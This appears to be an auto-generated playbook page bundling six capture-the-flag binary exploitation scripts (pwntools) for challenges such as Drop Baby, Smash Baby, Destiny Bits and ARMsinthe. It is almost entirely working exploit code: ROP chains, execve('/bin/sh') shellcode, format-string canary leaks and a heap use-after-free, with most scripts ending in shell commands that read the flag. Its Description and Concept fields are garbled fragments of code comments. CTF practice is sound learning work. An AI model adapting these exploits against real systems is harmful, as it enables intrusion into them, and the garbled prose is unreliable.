# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-803F420FC79B07F8`
> Repository: nobodyisnobody/write-ups
> Original path: Hack-A-Sat.4.Qualifiers/pwn/Drop.Baby/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack-A-Sat.4.Qualifiers/pwn/Drop.Baby/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 set register to load shellcode over us in rwx zone

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 set register to load shellcode over us in rwx zone

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import binascii

context.update(arch="riscv", os="linux")
context.log_level = 'info'

TICKET="yourticket_here"

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./drop-baby')

host, port = "drop.quals2023-kah5Aiv9.satellitesabove.me", "5300"

if args.REMOTE:
  p = remote(host,port)
  sla('please:\n', TICKET)
elif args.GDB:
  p = process('/home/interzone/work/qemu/qemu-7.2.0/build/riscv32-linux-user/qemu-riscv32 -E FLAG="Superflag!!!!" -E TIMEOUT=100000 -g 1235 ./drop-baby', shell=True)
else:
  p = process('/home/interzone/work/qemu/qemu-7.2.0/build/riscv32-linux-user/qemu-riscv32 -E FLAG="Superflag!!!!" -E TIMEOUT=100000 ./drop-baby', shell=True)

def send_b1(data):
  pkt = p32(0xdeadbeef,endian='big')+p8(0xb1)+data+p32(binascii.crc32(data),signed=True)
  p.send(pkt)

p.recvuntil('me!\n',drop=True)

'''
  494e4:       4532                    lw      a0,12(sp)
   494e6:       40f2                    lw      ra,28(sp)
   494e8:       6105                    addi    sp,sp,32
   494ea:       8082                    ret
'''
gadget1 = 0x494e4

'''
   3f386:       832a                    mv      t1,a0
   3f388:       5092                    lw      ra,36(sp)
   3f38a:       4512                    lw      a0,4(sp)
   3f38c:       45a2                    lw      a1,8(sp)
   3f38e:       4632                    lw      a2,12(sp)
   3f390:       46c2                    lw      a3,16(sp)
   3f392:       4752                    lw      a4,20(sp)
   3f394:       47e2                    lw      a5,24(sp)
   3f396:       4872                    lw      a6,28(sp)
   3f398:       5882                    lw      a7,32(sp)
   3f39a:       3522                    fld     fa0,40(sp)
   3f39c:       35c2                    fld     fa1,48(sp)
   3f39e:       3662                    fld     fa2,56(sp)
   3f3a0:       2686                    fld     fa3,64(sp)
   3f3a2:       2726                    fld     fa4,72(sp)
   3f3a4:       27c6                    fld     fa5,80(sp)
   3f3a6:       2866                    fld     fa6,88(sp)
   3f3a8:       3886                    fld     fa7,96(sp)
   3f3aa:       6165                    addi    sp,sp,112
   3f3ac:       8302                    jr      t1
'''
gadget2 = 0x3f386

'''
   3839c:	00000073          	ecall
   383a0:	8082                	ret
'''
ecall = 0x3839c

# first payload call again do_b2, with a greater size 600
data  = b'\x00'*0x70+p32(0xdeadbeef)+p32(gadget1)
data += flat({
  12: p32(600),
  28: p32(exe.sym['do_b2']),
})

data=data.ljust(296, b'\x00')
pkt = p32(0xdeadbeef,endian='big')+p8(0xb2)+data+p32(binascii.crc32(data),signed=True)
p.send(pkt)

# second payload read '/bin/sh' somewhere in .bss, then do execve('/bin/sh', 0,0) with ecall gadget
data  = b'\x00'*0x70+p32(0xdeadbeef)+p32(gadget1)
data += flat({
  12: p32(exe.sym['read']),
  28: p32(gadget2),
})
# read 8 bytes in .bss, for reading '/bin/sh' string
data += flat({
  4: p32(0),
  8: p32(exe.bss(0xa00)),
  12: p32(8),
  36: p32(gadget1),
  108: p32(0),
})

data += flat({
  12: p32(ecall),
  28: p32(gadget2),
})
# do execve syscall, execve('/bin/sh',0,0)
data += flat({
  4: p32(exe.bss(0xa00)),
  8: p32(0),
  12: p32(0),
  32: p32(221),
  36: p32(gadget1),
  108: p32(0),
})

data=data.ljust(596, b'\x00')
pkt = data+p32(binascii.crc32(data),signed=True)
p.send(pkt)

# send shell string
p.send('/bin/sh\x00')
sleep(0.1)
# now we got shell
p.sendline('id;cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- # return data between d1 and d2 simple execve shellcode (riscv)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="riscv", os="linux")
context.log_level = 'info'

exe = ELF('./smash-baby')

def logleak(name, val):  log.info(name+" = %#x" % val)
def sla(delim,line): return p.sendlineafter(delim,line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

TICKET="your ticket here"
host, port = "riscv_smash.quals2023-kah5Aiv9.satellitesabove.me", "5300"

if args.REMOTE:
  p = remote(host,port)
  sla('please:\n', TICKET)
else:
  p = process('qemu-riscv32 -E FLAG="Superflag!!!!" -E TIMEOUT=100000 ./smash-baby', shell=True)

stack = int(rcu('useful: ', '\n'),16)
logleak('stack', stack)

# simple execve shellcode (riscv)
shellc = asm('''
  auipc a0,0x0
  addi  a0,a0,24
  li a1,0
  li a2,0
  li a7,221
  ecall
  .string "/bin/sh"
''')

payload1 = 'ACEG\xfa\xce'+shellc.ljust(300,b'\x00')
p.sendafter('me!\n', payload1)

payload2 = 'ACEGBBaaaabaaacaaadaaaeaaafaaagaaahaaaiaaa'+p32(stack-396)
p.send(payload2)
sleep(0.2)
p.sendline('id;cat flag*;echo')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 set register to load shellcode over us in rwx zone

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./destiny_digits')

host, port = "flu.xxx", "10110"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

# set register to load shellcode over us in rwx zone
pl = b''
pl += b'\x09\xf1\x5b\x5b'	# pop rbx / pop rbx
pl += b'\x09\xf1\x5e\x5f'	# pop rsi / pop rdi
pl += b'\x09\xf1\x87\xfd'	# xchg ebp, edi  (will clear edi)
pl += b'\x09\xf1\xb6\x02'	# mov dh,2
# read shellcode on rwx zone
pl += b'\xb3\x03\x0f\x05'	# mov bl, 0x26 / syscall	(read 0, rsi, 0x100)
pl += b'\xb3\x0a\xff\xe6'       # jmp rsi

# transform payload in good format
pl = pl.ljust(128*4, b'\xff')
for i in range(128):
 sla('? ', str(u32(pl[i*4:(i*4)+4])))

p.recvuntil('...\n', drop=True)

# shellcode that executes /bin/busybox sh
shellc=asm('''
  push 59
  pop rax
  cdq
  lea rdi,fname[rip]
  push rdx
  lea rsi,[rdi+(arg1-fname)]
  push rsi
  push rdi
  push rsp
  pop rsi
  push 59
  pop rax
  syscall
fname:
  .string "/bin/busybox"
arg1:
  .string "sh"

''')
# send nopsled+shellcode
p.send(b'\x90'*0x60+shellc)
# got shell now
p.sendline('id; cat /flag')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="aarch64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./ARMsinthe')

host, port = "hctf.hackappatoi.com", "10003"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

sla('-> ', '%13$p')
canary = int(rcu('You said ', '\n'),16)
logleak('canary', canary)

sla('-> ', '%14$p')
stack = int(rcu('You said ', '\n'),16)
logleak('canary', canary)

payload = p64(0xdeadbeef)*8+p64(canary)+p64(0xcafebabe)+p64(0x5500000a80)+p64(0xdeadbeef)+p64(canary)+b'CCCCCCCC'+b'DDDDDDDD'+b'EEEEEEEE'+b'/bin/sh\x00'
sa('-> ', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("baby_heap")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "hctf.hackappatoi.com", "10008"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def create(pos, name):
  sla('> ','1')
  sla('> ', str(pos))
  sa(': ',name)

def free(pos):
  sla('> ','2')
  sla('> ', str(pos))

def check():
  sla('> ','3')
  sla('> ','0')

create(0,'quotidianabirra!')
create(1,'quotidianabirra!')
free(0)
create(2,'quotidianabirra!')
check()

sl('id;cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./sanity_drink')

host, port = "hctf.hackappatoi.com", "10001"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

payload = 'A'+b'\x00'*31+'A'+b'\x00'
p.sendline(payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Hack-A-Sat.4.Qualifiers/pwn/Drop.Baby/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack-A-Sat.4.Qualifiers/pwn/Drop.Baby/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack-A-Sat.4.Qualifiers/pwn/Smash.Baby/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack.lu.CTF.2023/pwn/Destiny.Bits/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hackappatoi.CTF.2022/pwn/ARMsinthe/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hackappatoi.CTF.2022/pwn/heap_baby_v2/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hackappatoi.CTF.2022/pwn/sanity_drink/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
